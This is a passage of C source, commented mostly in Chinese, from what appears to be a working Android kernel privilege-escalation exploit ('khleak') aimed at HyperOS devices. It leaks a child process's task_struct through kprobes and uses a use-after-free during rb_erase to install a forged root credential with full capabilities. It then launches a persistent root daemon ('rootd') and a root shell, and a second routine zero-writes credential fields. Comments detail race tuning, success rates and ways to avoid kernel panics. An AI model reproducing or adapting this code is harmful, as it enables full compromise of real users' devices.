		    (unsigned)getgid(), (unsigned)getegid(),
		    (unsigned long long)got);
		return -1;
	}
	LOG("[renew] REAL_CRED_ACTIVE uid=0 gid=0 cap=0x%llx",
	    (unsigned long long)got);
	return 0;
}

/*
 * holder 主体。由 start_holder() fork 出来，阻塞在下方的 read。
 */
static void holder_fn(void)
{
	unsigned char go;

	/*
	 * 改名。这一次 prctl 会触发 __set_task_comm，父进程据此取本进程的
	 * task_struct。判据是内核读回的 task->pid（见 start_holder），
	 * 与改名前的旧名无关 —— 旧名是从父进程继承的，不可预测，
	 * 上一版就是把它写成了常量才导致误判。
	 */
	(void)prctl(PR_SET_NAME, "khl-holder", 0, 0, 0);
	close(g_hw[1]);
	close(g_hr[0]);

	/*
	 * 【必须从 cpu0 挪开】
	 *
	 * 主进程 pin 在 cpu0，holder 继承了这个亲和性。
	 * 而 exec 线程也在 cpu0、locker 在 cpu1 —— holder 静默地
	 * 在那里睡眠等 pipe 不会占 CPU，但它和 exec 线程共享 runqueue，
	 * 会在 execve → exec_mmap 那几微秒里被调度器优先选用，
	 * 把窗口挤掉。
	 *
	 * 实测：加了 holder 后 del(head!=0) 从 1 变成 0。
	 * 把 holder 钉到最后一颗核，与 exec/locker 完全隔离。
	 */
	{
		int nc = cpu_count();

		(void)pin_cpu(nc > 2 ? nc - 1 : 1);
	}

	for (;;) {
		unsigned uid, euid, gid, egid;
		char msg[192];

		if (read(g_hw[0], &go, 1) != 1)
			_exit(0);

		/* 每一步都打日志：卡死时能看出停在哪个 syscall */
		dprintf(STDOUT_FILENO, "[holder] 收到 wake，开始取 id\n");
		uid = (unsigned)getuid();
		dprintf(STDOUT_FILENO, "[holder] getuid=%u\n", uid);
		euid = (unsigned)geteuid();
		gid = (unsigned)getgid();
		egid = (unsigned)getegid();
		/*
		 * 【文案修正】这里原来写的是“假 cred 生效”，
		 * 但它是在比较 uid 之前无条件打印的 —— 实操日志里出现过
		 * “假 cred 生效：uid=2000”，读起来就像成功了。
		 * 现在只报事实，是否生效交给下面的 uid==0 判断和父进程的判定。
		 */
		dprintf(STDOUT_FILENO,
			"[holder] 当前 id：uid=%u euid=%u gid=%u egid=%u\n",
			uid, euid, gid, egid);

		if (uid == 0 && euid == 0 && gid == 0 && egid == 0) {
			int rr[2] = { -1, -1 };
			char ok = 0;
			pid_t g = -1;

			if (pipe(rr) == 0)
				g = fork();
			dprintf(STDOUT_FILENO, "[holder] fork 孙子=%d\n", (int)g);
			if (g == 0) {
				/* 孙子：cred/real_cred 同指假 cred，可以安全 commit */
				char *argv[] = { "khleak", "rootd", NULL };

				close(rr[0]);
				dprintf(STDOUT_FILENO,
					"[renew] 孙子开始续期\n");
				if (renew_real_cred() == 0) {
					char one = 1;

					(void)write(rr[1], &one, 1);
					/*
					 * 只关多余 fd，保留 socket —— rootd 必须自己能
					 * 抱住伪装 cred 所在的那一页。
					 */
					close_extra_fds_keep_stream();
					execve("/proc/self/exe", argv, NULL);
					ERR("[renew] execve rootd errno=%d", errno);
				}
				_exit(0);
			}
			if (g > 0) {
				struct pollfd pfd = { .fd = rr[0],
						      .events = POLLIN };

				close(rr[1]);
				if (poll(&pfd, 1, 5000) > 0)
					(void)read(rr[0], &ok, 1);
				close(rr[0]);
			}
			if (g > 0 && ok == 1) {
				snprintf(msg, sizeof(msg),
					 "real=1 exit=1\n");
				if (write(g_hr[1], msg, strlen(msg)) < 0) {
					/*
					 * 主进程已死（或已 execve 成 su 并关掉了读端）。
					 *
					 * 【先判断 rootd 是否还在跑】
					 * rootd 就是刚才 fork 的孙子（execve 不改 pid），
					 * 它自己抱着一份 stream fd。
					 *
					 * 用 waitpid(WNOHANG) 而不是 kill(pid,0)：
					 * 僵尸对 kill(pid,0) 也返回成功，但它已经关掉 fd，
					 * 页随时可能被释放 —— 必须区分开。
					 *
					 * w == 0 → 仍在跑（持有载体页）
					 *   → 关掉自己的 fd，干净退出（usage 会读到 2）
					 * w != 0 → 已退出/已是僵尸
					 *   → 必须继续抱住页，常驻
					 */
					int st;
					pid_t w = waitpid(g, &st, WNOHANG);

					if (w == 0) {
						close_all_stream_fds();
						dprintf(STDOUT_FILENO,
							"[holder] rootd 在跑，交持页权后退出\n");
						_exit(0);
					}

					/* rootd 已不在：页可能已释放，不能退 */
					dprintf(STDOUT_FILENO,
						"[holder] rootd 已不在，常驻抱住页\n");
					for (;;) {
						while (waitpid(-1, NULL,
							       WNOHANG) > 0)
							;
						sleep(1);
					}
				}
				/*
				 * 正常路径：rootd 接管后干净退出。
				 *
				 * 【必须先关 stream fd】
				 * 让 rootd 成为页的唯一持有者，这样本进程
				 * exit_files → exit_creds 之间页不会消失，
				 * usage 一定读到 2 → 只减到 1，不 kfree。
				 *
				 * 这一步把“holder 必须永久常驻”变成了
				 * “holder 可以干净退出”，从而不再残留 uid=0 进程。
				 */
				close_all_stream_fds();
				LOG("[holder] rootd up; 已交持页权，exiting");
				_exit(0);
			}
			dprintf(STDOUT_FILENO,
				"[holder] renewal failed; keep waiting\n");
			/*
			 * 【异常常驻前必须脱离终端】
			 * 否则它会一直拿着 adb shell 的 pty，
			 * 导致退出 adb shell 时卡住（与 rootd 同一个坑）。
			 */
			{
				int nl = open("/dev/null", O_RDWR);

				(void)setsid();
				if (nl >= 0) {
					(void)dup2(nl, STDIN_FILENO);
					(void)dup2(nl, STDOUT_FILENO);
					(void)dup2(nl, STDERR_FILENO);
					if (nl > STDERR_FILENO)
						close(nl);
				}
			}
		}

		snprintf(msg, sizeof(msg),
			 "uid=%u euid=%u gid=%u egid=%u real=0 exit=0\n", uid,
			 euid, gid, egid);
		if (write(g_hr[1], msg, strlen(msg)) < 0)
			_exit(0);
	}
}

/*
 * fork holder 并泄漏它的 task_struct（存 g_task）。
 *
 * 必须开 trace 再 fork：task_struct 是 copy_process() 里分配的，
 * trace 记的 pid 是【父进程】。
 */
static int start_holder(void)
{
	uint64_t site = slide_addr(MIRO_LINK_TASK_ALLOC);
	uint64_t hits[16];
	long self = (long)getpid();
	int n;

	if (g_holder > 0)
		return 0;	/* 已存在 */
	if (pipe(g_hw) || pipe(g_hr)) {
		ERR("[holder] pipe 失败 errno=%d", errno);
		return -1;
	}

	/*
	 * 【task_struct 从哪来 —— 不用 kmem tracepoint】
	 *
	 * 实测（HyperOS 4.0.3.0）：
	 *   copy_process 走 alloc_task_struct_node()，触发的是
	 *   kmem:kmem_cache_alloc_node —— 而这个 event 在本镜像的 tracefs
	 *   里根本不存在（enable_event 回 -22 EINVAL）。
	 *   于是 kmem_cache_alloc 里没有任何 4800 字节的记录，
	 *   按尺寸兜底也扫不到，只能得到“候选=0”。
	 *
	 * 改用 __set_task_comm 的 x0：与 copy_process 的代码布局无关，
	 * 而且能用同一个探针读回 tsk->comm 自校验。
	 */
	{
		char spec[128];
		int rc;

		snprintf(spec, sizeof(spec),
			 "__set_task_comm task=%%x0:x64"
			 " comm=+0x%x(%%x0):string tpid=+0x%x(%%x0):u32",
			 MIRO_TASK_COMM, MIRO_TASK_PID);
		rc = kprobe_add("khl", "htask", spec, false);
		if (rc) {
			ERR("[holder] kprobe(htask) 失败 rc=%d（%s）", rc,
			    strerror(-rc));
			ERR("[holder] 无自校验就无法确认 task_struct，中止");
			return -1;
		}
	}

	(void)buffer_set_kb(1024);
	if (ev_arm("khl", "htask")) {
		ERR("[holder] arm htask 失败");
		(void)kprobe_del("khl", "htask");
		return -1;
	}
	/* 纯诊断：确认 task_struct 到底是不是走 kmem_cache_alloc（不影响结论） */
	(void)ev_arm("kmem", "kmem_cache_alloc");
	(void)tracing_set(0);
	(void)trace_clear();
	(void)tracing_set(1);

	g_holder = fork();
	if (g_holder < 0) {
		ERR("[holder] fork 失败 errno=%d", errno);
		return -1;
	}
	if (g_holder == 0) {
		/*
		 * 【绝对不在这里碰 tracing_on】
		 * tracing_on 是全局开关，子进程一关，父进程就收不到
		 * copy_process 的记录，task_struct 泄漏失败。
		 */
		holder_fn();
		_exit(0);
	}

	/*
	 * 父进程：轮询等子进程改名。
	 * 最多 40×25ms = 1s；子进程只是一个 prctl，正常几十毫秒内就到。
	 *
	 * 【接受条佯：tpid == 子进程 pid】
	 * tpid 是内核从 task+MIRO_TASK_PID 读回的 task->pid。
	 * 它等于子进程 pid，就同时证明三件事：
	 *   ① %x0 确实是 task_struct；
	 *   ② task_pid 偏移正确；
	 *   ③ 这块内存就是【子进程】的。
	 * 不再依赖“改名前的旧名是什么”—— 那个值不可预测，
	 * 上一版就是因此明明取到了正确指针却被判成失败。
	 */
	{
		uint64_t t = 0;
		long tpid = -1;
		char comm[32] = { 0 };
		int hit = 0;

		for (int i = 0; i < 40; i++) {
			usleep(25000);
			t = 0;
			tpid = -1;
			comm[0] = '\0';
			if (!trace_grab_htask("htask", (long)g_holder, &t,
					      &tpid, comm, sizeof(comm)) &&
			    t && tpid == (long)g_holder) {
				hit = 1;
				break;
			}
		}
		(void)tracing_set(0);
		ev_disarm("khl", "htask");
		ev_disarm("kmem", "kmem_cache_alloc");
		(void)kprobe_del("khl", "htask");

		close(g_hw[0]);
		close(g_hr[1]);
		g_hw[0] = g_hr[1] = -1;

		if (hit) {
			g_task = t;
			n = 1;
			LOG("[holder] task_struct = 0x%" PRIx64
			    "（tpid=%ld comm=\"%s\" 已校验）", t, tpid,
			    comm[0] ? comm : "?");
		} else {
			ERR("[holder] 未能确认子进程 task_struct："
			    "1s 内没有 tpid==%d 的记录（最后 tpid=%ld task=0x%" PRIx64
			    "）",
			    (int)g_holder, tpid, t);
			trace_debug_dump("htask", 6);
			n = 0;
		}
	}

	/*
	 * 【先读后清，但这里实际上已经没什么可读了】
	 * g_task 在上面就已经定好；clear 只为不把 htask 记录带进第一轮 one_uaf。
	 */
	/*
	 * 诊断（仅供对照，不参与判定）：kmem_cache_alloc 里到底有没有 4800 字节的记录。
	 * 这份输出解释的是“为什么旧办法扫不到”，不影响上面的结论。
	 */
	if (n <= 0) {
		int n_bytes, n_site;

		memset(hits, 0, sizeof(hits));
		n_bytes = collect_by_size(MIRO_TASK_STRUCT_SIZE, hits,
					  (int)(sizeof(hits) /
						sizeof(hits[0])),
					  (pid_t)self, NULL);
		memset(hits, 0, sizeof(hits));
		n_site = collect_site_sz(site, MIRO_TASK_STRUCT_SIZE, hits,
					 (int)(sizeof(hits) /
						sizeof(hits[0])),
					 (pid_t)self);
		LOG("[holder] 诊断（不采用）: bytes=%u 扫描=%d  call_site 扫描=%d",
		    (unsigned)MIRO_TASK_STRUCT_SIZE, n_bytes, n_site);
	}

	/* 读完了，现在才清，避免污染第一轮 one_uaf */
	(void)trace_clear();

	LOG("[holder] pid=%d task 候选=%d", (int)g_holder, n);

	if (n <= 0) {
		ERR("[holder] 未能取得可验证的 task_struct，中止");
		ERR("[holder] 不会拿未经证实的内核地址去写 cred");
		kill(g_holder, SIGKILL);
		waitpid(g_holder, NULL, 0);
		g_holder = -1;
		return -1;
	}

	/*
	 * 【不能再用 hits[n-1]】
	 * g_task 已经在上面由 __set_task_comm 自校验地填好了。
	 * 这里如果再写 g_task = hits[n-1]，就把已验证的值
	 * 换成了未经验证的扫描结果 —— 正是要避免的事。
	 */
	LOG("[holder] pid=%d g_task=0x%" PRIx64 " (+cred=0x%" PRIx64 ")",
	    (int)g_holder, g_task, g_task + MIRO_TASK_CRED);
	return 0;
}

/* 唤醒 holder 一次，读它的一句回报。0 = 有回复 */
static int ask_holder(char *buf, size_t cap)
{
	unsigned char go = 1;
	struct pollfd pfd;
	ssize_t n;

	if (g_holder <= 0 || g_hw[1] < 0 || g_hr[0] < 0)
		return -1;

	/* 先确认 holder 还活着（不是僵尸） */
	if (kill(g_holder, 0) != 0) {
		ERR("[holder] pid=%d 已不存在 errno=%d", (int)g_holder,
		    errno);
		return -1;
	}

	/* 清掉旧回复（非阻塞读空） */
	fcntl(g_hr[0], F_SETFL, O_NONBLOCK);
	while (read(g_hr[0], buf, cap) > 0)
		;

	/*
	 * 【写 wake 字节】
	 * holder 可能已死（管道无读者），write 会得到 EPIPE。
	 * 先忽略 SIGPIPE，否则进程直接被杀。
	 */
	if (write(g_hw[1], &go, 1) != 1) {
		ERR("[holder] wake 写失败 errno=%d", errno);
		fcntl(g_hr[0], F_SETFL, 0);
		return -1;
	}

	pfd.fd = g_hr[0];
	pfd.events = POLLIN;
	pfd.revents = 0;
	n = poll(&pfd, 1, 3000);
	if (n <= 0) {
		ERR("[holder] poll 超时/错误 n=%zd revents=0x%x holder_alive=%d",
		    n, (unsigned)pfd.revents, kill(g_holder, 0) == 0);
		fcntl(g_hr[0], F_SETFL, 0);
		return -1;
	}

	/* 【关键】read 必须保持非阻塞，否则 holder 不写就永久卡住 */
	n = read(g_hr[0], buf, cap - 1);
	fcntl(g_hr[0], F_SETFL, 0);
	if (n <= 0) {
		ERR("[holder] read 返回 %zd（holder 可能已退出）", n);
		return -1;
	}
	buf[n] = '\0';
	return 0;
}

/* one_uaf 在 reap 完成后调这个（仅在 plant_cred=1 时） */
static void one_uaf_notify_holder(void)
{
	char buf[192];

	if (g_holder <= 0 || g_hw[1] < 0 || g_hr[0] < 0) {
		g_holder = -1;
		return;
	}

	LOG("[holder] reap 完成，唤醒 holder");
	if (ask_holder(buf, sizeof(buf))) {
		LOG("[holder] 无回复");
		return;
	}
	LOG("[holder] 回复: %s", buf);

	if (strstr(buf, "real=1") && strstr(buf, "exit=1")) {
		int st = 0;

		if (waitpid(g_holder, &st, 0) == g_holder) {
			LOG("[holder] 已退出 status=%d", st);
			g_holder = -1;
			g_holder_exited = 1;
			g_holder_real = 1;
		}
	}
}

/*
 * ################################################################
 * #  fake-cred 提权：拿完整 capabilities                        #
 * ################################################################
 *
 * 零写原语只能清位，不能置位，所以【绝不可能】靠它把 cap 加上去。
 * 但 socket 写入的数据是任意可控的 —— 那就是一块可控内核内存。
 *
 * 流程：
 *   1. one_uaf(0, plant_cred=1)
 *        rb_erase 把 task->cred 换成 socket 页里的假 cred
 *        （ids 全 0，caps 全 FULLCAP，usage=2 不释放）
 *   2. setgroups(0, NULL)
 *        may_setgroups() 看到 fake 的 CAP_SETGID → 通过
 *        prepare_creds() → cred_jar 里 kzalloc 真内存
 *        memcpy(new, fake, 184)          ← 内核替我们复制 caps
 *        commit_creds()  → task->cred = new（真 cred_jar 对象）
 *   3. 验证 CapEff 是否真的是 FULLCAP
 *
 * 【持有的 socket 不能关】
 *   新 cred 的 security 指针仍指向 socket 页里的 blob。关掉 socket
 *   会让页被释放，后续 SELinux 钩子解引用就悬空。所以成功路径
 *   不调 reclaim_release()，页在进程存活期间一直有效。
 */
static int plant_fake_creds(int attempts)
{
	unsigned r, e, s, f;
	int rooted = 0;
	/* 统计：用来回答“到底是时序还是布局”，不再靠猜 */
	int n_round = 0, n_page_miss = 0, n_page_hit = 0;
	int n_win_closed = 0, n_win_no_effect = 0;

	LOG("");
	LOG("=== fake-cred 提权（目标：uid=0 + FULLCAP）===");

	/*
	 * 先把 /data/local/tmp 放开（用当前 uid=2000 的 owner 身份）。
	 * 否则 holder/rootd 起来后还是没法 ls / 读 ko。
	 */
	(void)plant_ensure_tmp_access();

	/*
	 * fork holder 并泄漏它的 task_struct。
	 *
	 * g_task 从这里开始指向【holder】而不是本进程 —— 这是关键：
	 * UAF 写在 g_task + MIRO_TASK_CRED，也就是 holder 的 task->cred。
	 * 本进程自己的 cred 不受影响，所以本进程永远不会触发
	 * commit_creds 的 BUG_ON(task->cred != task->real_cred)。
	 */
	if (start_holder()) {
		ERR("[cred] 无法建立 holder，中止");
		return 1;
	}

	for (int i = 1; i <= attempts && !rooted; i++) {
		if (plant_over_budget()) {
			ERR("[budget] 已跑 %d 秒，中止", plant_elapsed_s());
			break;
		}

		LOG("--- fake-cred attempt %d/%d ---", i, attempts);
		n_round++;
		g_win_open = 0;	/* 每轮先清零，防上一轮的残留 */

		/*
		 * one_uaf 内部流程：
		 *   reclaim_stream 铺 fake cred（node/cred 分离）
		 *   waitpid → release_task → rb_erase
		 *     → holder->cred = fake cred 地址
		 *     → 随后 str xzr 把 uid/gid 清 0
		 *   最后调 one_uaf_notify_holder() 唤醒 holder
		 */
		if (one_uaf(0, 1)) {
			n_page_miss++;
			LOG("[cred] 本轮未命中（窗口/页）");
			reclaim_release();
			if (g_holder_real) {
				rooted = 1;
				break;
			}
			if (g_holder <= 0) {
				ERR("[cred] holder 已消失，中止");
				break;
			}
			plant_cool();
			continue;
		}

		if (g_holder_real) {
			rooted = 1;
			break;
		}
		if (g_holder <= 0) {
			ERR("[cred] holder 已消失，中止");
			break;
		}

		LOG("[cred] 假 cred 未生效，重试");
		/*
		 * 【v25 修正】这里以前无条件判 hazard 并中止。
		 *
		 * 事实：one_uaf() 返回 0 只代表“页抢到了 + 子进程是 SIGKILL”，
		 * 【不】代表窗口打开。日志里最常见的是紧邻上一行：
		 *     [uaf] del=2048  del(head!=0)=0
		 * 即窗口根本没开、一个字节都没写 —— 完全安全，重试即可。
		 *
		 * v24 把这种情况也当成“留下悬挂节点”，使第一轮失败就整轮中止
		 * 并要求重启，成功率被锁死在单轮命中率（实测 30%）。
		 *
		 * 现在按 g_win_open 分开计：
		 *   窗口没开          → 正常重试（什么都没写）
		 *   窗口开了但没写中  → 也重试，但累计；连续 3 次才提示布局问题
		 */
		n_page_hit++;
		if (g_win_open) {
			n_win_no_effect++;
			ERR("[cred] 窗口开了但没写中（第 %d 次）—— "
			    "更像 node_off / 平铺相位错，不是时序问题",
			    n_win_no_effect);
		} else {
			n_win_closed++;
			LOG("[cred] 本轮窗口没开（del(head!=0)=0），"
			    "一个字节都没写，安全重试");
		}
		plant_cool();
		if (n_win_no_effect >= 3) {
			ERR("[cred] 连续 %d 轮窗口开但没写中，停手。",
			    n_win_no_effect);
			ERR("[cred]   这不是时序问题：请用 --sweep 扫平铺相位，"
			    "或核对 node_off = (victim+120) & 0x1fff");
			break;
		}
	}

	LOG("");
	LOG("[cred] 统计：共 %d 轮｜窗口没开 %d｜页未命中 %d｜"
	    "窗口开未写中 %d｜页已抢到 %d",
	    n_round, n_win_closed, n_page_miss, n_win_no_effect,
	    n_page_hit);
	if (n_round > 0) {
		/* 用千分比避开浮点（NDK 下 printf %f 会拉进来一堆东西） */
		int open_permille = (n_win_closed + n_win_no_effect) * 1000 /
				    n_round;

		LOG("[cred] 窗口开启率 %d.%d%%（%d/%d）",
		    open_permille / 10, open_permille % 10,
		    n_win_closed + n_win_no_effect, n_round);
	}

	if (!rooted) {
		ERR("[cred] fake-cred %d 轮均失败", attempts);
		if (n_win_no_effect > 0) {
			ERR("[cred] 其中 %d 轮窗口确实开了却没写中 → 定向看平铺相位/node_off",
			    n_win_no_effect);
		} else if (n_round > 0) {
			ERR("[cred] 全部是窗口没开（del(head!=0)=0）→ 内核里没留下任何东西，"
			    "可以直接重跑；要提高命中就调竞态参数，不是改布局");
		}
		return 1;
	}

	LOG("");
	LOG("==================== 提权成功 ====================");
	LOG("rootd 已在 uid=0 + FULLCAP 下常驻");
	LOG("==============================================");

	/*
	 * 【本进程可以直接退出】
	 *
	 * rootd 是 holder 的孙子 fork 出来的，已经是独立进程。
	 * 它的 cred 是 prepare_creds() 分配的 cred_jar 对象，
	 * 其中 security 由 security_prepare_creds() 重新 kzalloc，
	 * 【不是】socket 页里的假 blob。
	 *
	 * rootd 自己也通过 close_extra_fds_keep_stream() 抱着一份
	 * socket fd，所以即使本进程退出、那一页也不会被释放。
	 *
	 * （早期版本在这里 fork 了一个 khl-guard 长期抱 socket，
	 *  前提是错的，已删除。）
	 */
	if (g_hold) {
		LOG("[cred] --hold：本进程挂住 pid=%d，便于外部验证",
		    (int)getpid());
		for (;;) {
			read_ids(&r, &e, &s, &f);
			sleep(10);
		}
	}

	/*
	 * 【不需要额外的持页守护进程】
	 *
	 * rootd 自己通过 close_extra_fds_keep_stream() 抱着 socket fd，
	 * 所以那一页在 rootd 活着期间一直有效。
	 *
	 * 而 rootd 的 cred 是 prepare_creds() 分配的真 cred_jar 对象：
	 *   内核会先把 new->security 置 NULL，再调 security_prepare_creds()
	 *   重新 kzalloc 一份合法 blob。
	 * 所以 rootd 完全不依赖 socket 页里的假 blob，可以自由退出。
	 *
	 * 曾经在这里 fork 一个 khl-guard 长期抱着 socket，现已去掉：
	 * 它没用，而且是你要求去掉的“多余进程”。
	 */
	LOG("[cred] 完成。rootd 是唯一的高权进程");
	LOG("[cred] 清理：su -c \"khleak clean\"");

	/*
	 * 【g_exec_sh：直接进 root shell】
	 *
	 * 旧零写路径会 execve(/system/bin/sh)，但 fake-cred 路径下
	 * 本进程自己的 cred 根本没被改（被改的是 holder），
	 * 所以不能直接 exec sh（那会是个 uid=2000 的 shell）。
	 *
	 * 正确做法：exec 自己进 `su` —— 它会连 rootd，
	 * 由 rootd 的 fork 子进程带真 root cred 去 exec sh。
	 * 这样 `khleak root` 才能如文档所说“一条命令到 root shell”。
	 */
	if (g_exec_sh) {
		char *av[] = { "khleak", "su", NULL };

		LOG("");
		LOG("[cred] 进入 root shell（khleak su）…");
		execve("/proc/self/exe", av, NULL);
		ERR("[cred] execve(su) 失败 errno=%d（改用 khleak su）", errno);
	}
	return 0;
}

/*
 * 孙子进程在 execve rootd 之前关 fd，但【必须保留 socket fd】。
 *
 * ###############################################################
 * #  为什么必须保留                                              #
 * #                                                             #
 * #  rootd 的 cred 是真 cred_jar 对象，但 cred->security 仍指向  #
 * #  socket 页里的假 LSM blob。这块页由 skb 持有，所以只要还有  #
 * #  任何一个 fd 引用着那个 socket，页就不会被释放。            #
 * #                                                             #
 * #  旧代码无条件 close 3..1023，导致 rootd 自己不持有引用，  #
 * #  完全依赖主进程 / khl-guard / holder 活着。这三个一旦都会  #
 * #  被 pkill 或 OOM 收掉，页就释放：                          #
 * #    - SELinux 钩子读 cred->security → 野指针 → 可能 panic   #
 * #    - rootd 退出时 kfree(野指针) → kernel BUG at mm/slub.c  #
 * #                                                             #
 * #  所以：rootd 自己抱一份 socket fd，成为自立的持有者。       #
 * ###############################################################
 */
static void close_extra_fds_keep_stream(void)
{
	for (int fd = 3; fd < 1024; fd++) {
		int keep = 0;

		for (int i = 0; i < g_nstream; i++) {
			if (fd == g_stream[i][0] || fd == g_stream[i][1]) {
				keep = 1;
				break;
			}
		}
		if (!keep)
			close(fd);
	}
}

/*
 * 把载体 socket 的 fd 全部关掉（只关本进程的副本）。
 *
 * ###############################################################
 * #  为什么 holder 退出前必须调这个                              #
 * #                                                             #
 * #  holder 的 task->cred 指向 socket 页里的假 cred，            #
 * #  所以它的 cred->security 也在那一页上。                    #
 * #                                                             #
 * #  进程退出时内核的顺序是：                                    #
 * #    exit_files()   关闭 fd → 如果这是最后一个引用，页被释放 #
 * #    ...                                                     #
 * #    exit_creds() → put_cred → 读 cred->usage                #
 * #                                                             #
 * #  如果 holder 自己抱着最后一仹 fd，那么 exit_files 会先释放页，#
 * #  然后 exit_creds 从【已释放的页】读 usage：                  #
 * #    - 读到 2  → 只减到 1，安全（但这靠运气）               #
 * #    - 读到 1  → 走 __put_cred → kfree(socket 页地址)        #
 * #                 非 slab 地址 → kernel BUG                    #
 * #                                                             #
 * #  反过来：先关 fd，让 rootd 成为唯一持有者，                  #
 * #  页在 holder 退出期间仍然有效，usage 必定读到 2 → 安全退出。 #
 * #                                                             #
 * #  这就把“holder 必须永久常驻”变成了“holder 可以干净退出”。  #
 * ###############################################################
 */
static void close_all_stream_fds(void)
{
	for (int i = 0; i < g_nstream; i++) {
		if (g_stream[i][0] >= 0) {
			close(g_stream[i][0]);
			g_stream[i][0] = -1;
		}
		if (g_stream[i][1] >= 0) {
			close(g_stream[i][1]);
			g_stream[i][1] = -1;
		}
	}
}

static int plant_zero_creds(int attempts, int exec_sh)
{
	static const unsigned offs[] = { 0x08, 0x18, 0x20 };
	static const char *names[] = { "uid/gid", "euid/egid", "fsuid/fsgid" };
	uint64_t cred_kva = 0;
	unsigned r, e, s, f;
	int all_ok = 1;
	int no_win = 0;

	/* 连续这么多轮窗口没打开就早停，避免白白刷机 */
	const int WINDOW_GIVE_UP = 5;

	/*
	 * 必须先读出 cred 对象的真实地址。
	 * g_task + MIRO_TASK_CRED 是 task_struct 里 cred 【字段】的地址，
	 * 用它 +0x08 会写到 task_struct 内部，而不是 cred。
	 */
	if (leak_cred(g_slide, &cred_kva)) {
		ERR("[cred] cred 地址泄露失败，中止");
		return 1;
	}

	read_ids(&r, &e, &s, &f);
	LOG("[cred] before: uid=%u euid=%u suid=%u fsuid=%u", r, e, s, f);
	LOG("[cred] 将写 8 字节零到 cred+0x08（uid+gid 同一个字）");
	LOG("[cred] 其余 euid/suid/fsuid 交给 setresuid 补齐，只需 1 轮 UAF");

	/*
	 * 【先试零轮：也许已经是 root】
	 *
	 * 比如上一次跑成功过、或 --run 之前已经改过 cred。
	 * 这时直接走 setresuid 补齐，一次 UAF 都不用做。
	 */
	if (finish_ids_via_syscalls() == 0)
		goto done;

	for (unsigned k = 0; k < 3; k++) {
		uint64_t tgt = cred_kva + offs[k];
		int landed = 0;

		read_ids(&r, &e, &s, &f);
		if (slot_ok(k, r, e, s, f)) {
			LOG("[cred] +0x%02x (%s) 已经是 0，跳过", offs[k],
			    names[k]);
			continue;
		}

		LOG("");
		LOG("=== cred+0x%02x (%s) -> 0x%" PRIx64 " 写 0 ===",
		    offs[k], names[k], tgt);

		for (int i = 1; i <= attempts; i++) {
			int rc;

			if (plant_over_budget()) {
				ERR("[budget] 已跑 %d 秒（预算 %d），中止。",
				    plant_elapsed_s(), g_budget_s);
				all_ok = 0;
				goto done;
			}

			LOG("--- cred +0x%02x attempt %d/%d ---", offs[k], i,
			    attempts);
			rc = one_uaf(tgt, 0);
			/*
			 * 【重要】rc==0 只代表“页抢到 + 僵尸是 SIGKILL”，
			 * 不证明写入生效。写入生效只看下面的 uid。
			 */
			if (rc == 0)
				LOG("[cred] 基础设施就绪（页+SIGKILL）");

			read_ids(&r, &e, &s, &f);
			if (slot_ok(k, r, e, s, f)) {
				LOG("[cred] +0x%02x 写入已生效：uid=%u euid=%u "
				    "fsuid=%u", offs[k], r, e, f);
				landed = 1;
				break;
			}

	/*
	 * 【早停】连续多轮窗口都未打开（del(head!=0)=0）时，
	 * 继续跑就是纯浪费时间——因为 rb_erase 根本没发生，
	 * 不管载体多准都不可能写到 cred。
	 */
			if (plant_window_open()) {
				no_win = 0;
			} else if (++no_win >= WINDOW_GIVE_UP) {
				ERR("[cred] 连续 %d 轮窗口都没打开（del(head!=0)=0），"
				    "继续跑无意义，中止。", no_win);
				ERR("[cred] 排查时可加 --diag 开 rs/tk/ems/emr 探针");
				all_ok = 0;
				goto done;
			}
			plant_cool();
		}

		read_ids(&r, &e, &s, &f);
		LOG("[cred] 现在: uid=%u euid=%u suid=%u fsuid=%u", r, e, s,
		    f);
		if (!landed) {
			ERR("[cred] +0x%02x (%s) %d 轮均未生效", offs[k],
			    names[k], attempts);
			all_ok = 0;
		}

		/*
		 * 【关键优化】只要 uid 归零（+0x08 成功），就立刻用
		 * setresuid/setresgid 把 euid/suid/fsuid 一起补齐，
		 * 不再为 +0x18 / +0x20 多抢两轮窗口。
		 *
		 * 成功率：单轮 50% 时，3 轮全成只有 12.5%，一轮 50%。
		 */
		if (k == 0 && landed && finish_ids_via_syscalls() == 0)
			goto done;
	}

	/* 系统调用路径没成，兜底：再试一次（可能 suid 挡住了） */
	(void)finish_ids_via_syscalls();

done:
	reclaim_release();

	read_ids(&r, &e, &s, &f);
	LOG("");
	LOG("[cred] 最终: uid=%u euid=%u suid=%u fsuid=%u", r, e, s, f);

	/*
	 * 【成功判据放宽到 euid==0】
	 *
	 * 三个槽分别覆盖 uid / euid / fsuid。真正决定“能不能干事”的是 euid，
	 * fsuid 只影响文件访问权限（对 /data/local/tmp 本来就无影响）。
	 * 强制要求三个全成会把单轮成功率从 ~36% 拉到 ~21%，徒增重跑次数。
	 * 所以：euid==0 就承认成功，fsuid 未清零只警告。
	 */
	if (e == 0) {
		LOG("[cred] === 提权成功：euid=0 ===");

		/*
		 * fsuid 万一还没归零（系统调用路径也没成功），
		 * 再用 setfsuid 试一次——这是最后一道保险。
		 * 之前实测就是 fsuid=2000 导致 cd 能进、ls 被拒。
		 */
		normalize_fsuid();
		read_ids(&r, &e, &s, &f);

		if (r != 0)
			ERR("[cred] 警告：uid 仍为 %u（不影响 root 操作）", r);
		if (f != 0) {
			ERR("[cred] 警告：fsuid 仍为 %u —— 文件操作会被拒", f);
			ERR("[cred]       可再跑一次本命令补 cred+0x20");
		}

		if (g_spawn_rootd) {
			int rc = spawn_rootd();

			if (rc)
				ERR("[rootd] spawn 失败");
			usleep(500000);
			LOG("[rootd] 现在可以：khleak su");
			return 0;
		}
		/*
		 * 【关键】先把 /data/local/tmp 打通。
		 *
		 * uid=0 但 Bnd 不含 CAP_DAC_OVERRIDE，所以对
		 * drwxrwx--x shell:shell 的目录依然是 others（只有 x）：
		 *     cd 能进，ls 被拒，ksud 读不了 ko。
		 *
		 * 用 owner 身份 chmod 0777 一次性解决，不需要任何 cap。
		 */
		(void)plant_ensure_tmp_access();

		if (exec_sh) {
			/*
			 * Reenvía --fsuid/--fsgid si el usuario los pasó a
			 * root/plant: sin esto el feature documentado era
			 * inoperante (root_shell_run los sabía parsear pero
			 * nadie se los entregaba).
			 */
			char *argv2[10];
			static char fsbuf[16], fgbuf[16];
			int na = 0;

			argv2[na++] = (char *)"khleak";
			argv2[na++] = (char *)"root-shell";
			if (g_fsuid_arg >= 0) {
				argv2[na++] = (char *)"--fsuid";
				snprintf(fsbuf, sizeof(fsbuf), "%d",
					 g_fsuid_arg);
				argv2[na++] = fsbuf;
			}
			if (g_fsgid_arg >= 0) {
				argv2[na++] = (char *)"--fsgid";
